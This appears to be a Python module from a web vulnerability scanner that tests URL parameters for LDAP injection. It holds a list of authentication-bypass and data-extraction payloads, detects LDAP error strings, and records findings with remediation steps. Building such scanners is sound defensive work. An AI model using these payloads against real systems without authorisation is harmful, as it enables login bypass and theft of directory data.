from core.requestor import Requestor
from core.utils import logger


class LDAPInjector:
    """
    LDAP Injection Scanner.
    Tests login and search fields with LDAP-breaking metacharacters.
    """
    def __init__(self, url):
        self.url = url
        self.requestor = Requestor()
        self.vulnerabilities = []
        self.technologies = []

    def set_technologies(self, technologies):
        self.technologies = technologies

    def run(self):
        logger.info(f"[*] Testing for LDAP Injection on {self.url}")

        # LDAP injection payloads targeting authentication bypass and info disclosure
        payloads = {
            # Authentication bypass
            "auth_bypass": [
                "*",
                "*)(&",
                "*)(|(&",
                "admin)(&(password=*))",
                "*()|%26'",
                "admin)(!(&(1=0)))",
                "admin)(|(password=*))",
                "*))%00",
            ],
            # Attribute/data extraction
            "extraction": [
                "*(|(objectClass=*))",
                "*)(uid=*",
                "x)()(cn=*",
            ]
        }

        # Indicators of LDAP errors or abnormal responses
        error_indicators = [
            "ldap", "LDAP", "distinguishedName", "objectClass",
            "javax.naming", "LDAPException", "invalid DN",
            "filter:", "search filter", "bad search filter",
            "org.springframework.ldap"
        ]

        test_params = ["username", "user", "login", "email", "uid", "query", "search", "q"]

        all_payloads = payloads["auth_bypass"] + payloads["extraction"]

        for param in test_params:
            for payload in all_payloads:
                test_url = f"{self.url}?{param}={payload}"
                try:
                    response = self.requestor.get(test_url)
                    if response and any(ind in response.text for ind in error_indicators):
                        finding = {
                            "type": "LDAP Injection",
                            "url": test_url,
                            "severity": "High",
                            "risk_name": f"LDAP Injection via '{param}' parameter",
                            "impact": (
                                "Attacker can bypass LDAP-based authentication (login as admin without password), "
                                "extract all directory entries (usernames, emails, phone numbers), "
                                "or modify LDAP schema if write permissions are available."
                            ),
                            "evidence": f"LDAP-related error/indicator detected with payload: '{payload}' in '{param}'",
                            "confidence": "Medium",
                            "solution": [
                                "Use LDAP-specific input escaping for all user-supplied data (escape *, (, ), \\, NUL).",
                                "Use parameterized LDAP queries (similar to prepared statements in SQL).",
                                "Apply a principle of least privilege to the LDAP service account.",
                                "Disable anonymous LDAP binds on the directory server.",
                                "Implement input validation to reject special LDAP metacharacters.",
                            ]
                        }
                        self.vulnerabilities.append(finding)
                        logger.log_risk(
                            vuln_type="LDAP Injection",
                            target=test_url,
                            risk_level="High",
                            impact=finding["impact"],
                            evidence=finding["evidence"],
                            confidence="Medium",
                            solution=finding["solution"]
                        )
                        return self.vulnerabilities  # One finding is enough
                except Exception as e:
                    logger.error(f"LDAP scanner error on {test_url}: {e}")

        return self.vulnerabilities
